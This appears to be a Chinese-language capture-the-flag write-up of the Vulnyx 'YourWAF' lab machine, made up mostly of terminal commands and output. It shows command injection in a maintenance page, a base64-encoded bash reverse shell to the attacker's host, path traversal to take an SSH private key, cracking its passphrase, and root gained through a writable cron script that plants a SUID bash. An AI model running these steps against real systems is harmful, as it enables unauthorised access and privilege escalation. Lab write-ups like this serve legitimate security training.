---
date: 2025-02-11T13:08:02+08:00
title : 'Vulnyx-YourWAF'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.1.71 -p 22,80,3000 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 1c:ec:5c:5b:fd:fc:ba:f3:4c:1b:0b:70:e6:ef:bf:12 (ECDSA)
|_  256 26:18:c8:ec:34:aa:d5:b9:28:a1:e2:83:b0:d3:45:2e (ED25519)
80/tcp   open  http    Apache httpd 2.4.59 ((Debian))
|_http-server-header: Apache/2.4.59 (Debian)
|_http-title: 403 Forbidden
3000/tcp open  http    Node.js (Express middleware)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
MAC Address: 08:00:27:B7:E3:9F (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl -v http://192.168.1.71/
*   Trying 192.168.1.71:80...
* Connected to 192.168.1.71 (192.168.1.71) port 80
* using HTTP/1.x
> GET / HTTP/1.1
> Host: 192.168.1.71
> User-Agent: curl/8.11.1
> Accept: */*
>
* Request completely sent off
< HTTP/1.1 302 Found
< Date: Tue, 11 Feb 2025 05:12:21 GMT
< Server: Apache/2.4.59 (Debian)
< Upgrade: h2,h2c
< Connection: Upgrade
< Location: http://www.yourwaf.nyx
< Content-Length: 0
< Content-Type: text/html; charset=UTF-8
<
* Connection #0 to host 192.168.1.71 left intact

$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.71    www.yourwaf.nyx yourwaf.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

正常加载了

```text
$ wfuzz -c --hc 302 -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://192.168.1.71/ -H "Host: FUZZ.yourwaf.nyx" -H 'User-Agent: Mozilla/5.0 (X11; U; Linux i686; en-US; rv:1.8.0.12) Gecko/20070530 Fedora/1.5.0.12-1.fc6 Firefox/1.5.0.12'
000000001:   200        170 L    685 W      10705 Ch    "www"
000000633:   200        13 L     28 W       290 Ch      "maintenance"
000009532:   400        10 L     35 W       311 Ch      "#www"
000010581:   400        10 L     35 W       311 Ch      "#mail"

$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.71    www.yourwaf.nyx yourwaf.nyx maintenance.yourwaf.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

执行命令

然后您可以执行维护服务器的命令

```text
$ curl 'http://maintenance.yourwaf.nyx/?cmd=whoami'
<!DOCTYPE html>
<html>
<body>
    <h1>Ejecución de comandos</h1>
    <p>A continuación puede ejecutar comandos para el mantenimiento del servidor</p>
    <form>
        <input type="text" name="cmd">
        <input type="submit" value="Ejecutar">
    </form>
    <br>
    <h2>whoami</h2><pre>www-data
</pre></body>
</html>

$ echo 'bash -c "bash -i >& /dev/tcp/192.168.1.32/1234 0>&1"' | base64
YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuMzIvMTIzNCAwPiYxIgo=
```

构造出来

```text
printf YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuMzIvMTIzNCAwPiYxIgo=|base64 -d|sh
```

执行一下

```text
$ nc -lvnp 1234
www-data@yourwaf:/tmp$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

$ whatweb http://192.168.1.71:3000/
http://192.168.1.71:3000/ [200 OK] Country[RESERVED][ZZ], IP[192.168.1.71], X-Powered-By[Express]

www-data@yourwaf:/tmp$ ./pspy64
...
2025/02/11 07:24:03 CMD: UID=33    PID=1037   | /usr/sbin/apache2 -k start
2025/02/11 07:24:03 CMD: UID=0     PID=557    | node /opt/nodeapp/server.js
...
2025/02/11 07:18:25 CMD: UID=0     PID=1859   | PM2 v5.4.0: God Daemon (/root/.pm2)
2025/02/11 07:18:25 CMD: UID=0     PID=1860   | /bin/bash /opt/nodeapp/copylogs.sh
...

www-data@yourwaf:/tmp$ ls -la /opt/nodeapp/copylogs.sh
-rwxrwxr-x 1 root copylogs 111 May 26  2024 /opt/nodeapp/copylogs.sh

www-data@yourwaf:/tmp$ cat /opt/nodeapp/copylogs.sh
#!/bin/bash

# Copia de logs de modsecurity cada 10 sec

cp /var/log/apache2/modsec_audit.log /opt/nodeapp/logs

www-data@yourwaf:/tmp$ cat /opt/nodeapp/server.js
const express = require('express')
const { exec } = require('child_process');
var path = require('path');

const app = express()
const port = 3000

const apiToken = '8c2b6a304191b8e2d81aaa5d1131d83d';


function checkApiToken(req, res, next) {
  let sendApiToken = req.query["api-token"] ?? '';
  if (apiToken !== sendApiToken) {
    res.send("Unauthorized.")
    return;
  }
  next();
}

app.use('/logs', (req, res) => {
  let path_to_file = __dirname + '/logs/modsec_audit.log'
  res.sendFile(path_to_file)
})


app.get('/', checkApiToken, (req, res) => {
  res.send('API de mantenimiento!');
})

app.get('/restart', checkApiToken, (req, res) => {
  exec('reboot', (error, stdout, stderr) => {
    if (error) {
      res.send(`exec error: ${error}`)
      return;
    }
    res.send('Restarting server...');
  });
})

app.get('/readfile', checkApiToken, (req, res) => {
  let file = req.query["file"] ?? '';
  if (file === '') {
    res.send('Error: need file')
    return;
  }
  if (file.indexOf('passwd') !== -1) {
    res.send('ForbiddenError: Forbidden')
    return;
  }
  let path_to_file = __dirname + file
  res.sendFile(path.resolve(path_to_file))
})


app.listen(port,  () => {
  console.log(`Example app listening on port ${port}`)
})

www-data@yourwaf:/tmp$ cat /etc/passwd | grep sh
root:x:0:0:root:/root:/bin/bash
tester:x:1000:1000:tester,,,:/home/tester:/bin/bash
sshd:x:102:65534::/run/sshd:/usr/sbin/nologin

$ curl -o id_rsa 'http://www.yourwaf.nyx:3000/readfile?api-token=8c2b6a304191b8e2d81aaa5d1131d83d&file=../../../../home/tester/.ssh/id_rsa'

$ john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
wafako           (id_rsa)

$ ssh -i id_rsa tester@192.168.1.71
Enter passphrase for key 'id_rsa':wafako

tester@yourwaf:~$ id
uid=1000(tester) gid=1000(tester) grupos=1000(tester),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev),1001(copylogs)

tester@yourwaf:~$ cat user-afa83c8bac2338a439766f22e8245636.txt
32056d6dd51c2bb5ef2a002c546cc255

tester@yourwaf:~$ cat /opt/nodeapp/copylogs.sh
#!/bin/bash

# Copia de logs de modsecurity cada 10 sec

cp /bin/bash /tmp/bash
chmod +s /tmp/bash
# cp /var/log/apache2/modsec_audit.log /opt/nodeapp/logs

tester@yourwaf:/tmp$ ls -la
total 1272
drwxrwxrwt  9 root root    4096 feb 11 07:33 .
drwxr-xr-x 18 root root    4096 may 15  2024 ..
-rwsr-sr-x  1 root root 1265648 feb 11 07:35 bash
drwxrwxrwt  2 root root    4096 feb 11 06:09 .font-unix
drwxrwxrwt  2 root root    4096 feb 11 06:09 .ICE-unix
drwx------  3 root root    4096 feb 11 06:09 systemd-private-19b44057757b4c36849ae832c5f314aa-apache2.service-DEhrwM
drwx------  3 root root    4096 feb 11 06:09 systemd-private-19b44057757b4c36849ae832c5f314aa-systemd-logind.service-twJRcH
drwx------  3 root root    4096 feb 11 06:09 systemd-private-19b44057757b4c36849ae832c5f314aa-systemd-timesyncd.service-oIemxp
drwxrwxrwt  2 root root    4096 feb 11 06:09 .X11-unix
drwxrwxrwt  2 root root    4096 feb 11 06:09 .XIM-unix

tester@yourwaf:/tmp$ ./bash -p
bash-5.2# id
uid=1000(tester) gid=1000(tester) euid=0(root) egid=0(root) grupos=0(root),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev),1000(tester),1001(copylogs)

bash-5.2# cat root-e765ca897810e6e2da0e594113bfe9b3.txt
a86f99d5be34faec32e3cfd477a8a282
```

原页链接（显示文字与地址不同）

```text
http://www.yourwaf.nyx
```
